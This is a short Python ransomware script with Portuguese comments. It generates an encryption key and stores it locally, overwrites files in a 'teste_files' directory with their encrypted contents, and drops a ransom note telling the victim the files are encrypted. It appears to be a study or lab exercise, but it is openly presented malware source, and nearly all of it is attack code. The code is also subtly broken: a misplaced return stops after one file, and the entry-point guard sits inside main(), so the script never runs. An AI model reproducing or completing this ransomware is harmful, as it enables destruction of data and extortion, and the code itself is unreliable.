from cryptography.fernet import Fernet
import os

#1. Gerar uma chave de criptografia e salvar

def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

#2. Carregar a chave salva
def carregar_chave():
    return open("chave.key", "rb").read()

#3. Criptografar um unico arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
        dados_encriptados = f.encrypt(dados)
        with open(arquivo, "wb") as file:
            file.write(dados_encriptados)

#4. Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    listas =[]
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"):
                listas.append(caminho)
                return listas

#5. Mensagem de resgate
def criar_mensagem_resgate():
    with open("LEIA-ISSO.TXT", "w") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Para descriptografá-los, você precisa da chave de criptografia.\n")

#6. Execução principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("teste_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Todos os arquivos foram criptografados. Leia o arquivo LEIA-ISSO.TXT para instruções.")

    if __name__ == "__main__":
        main()
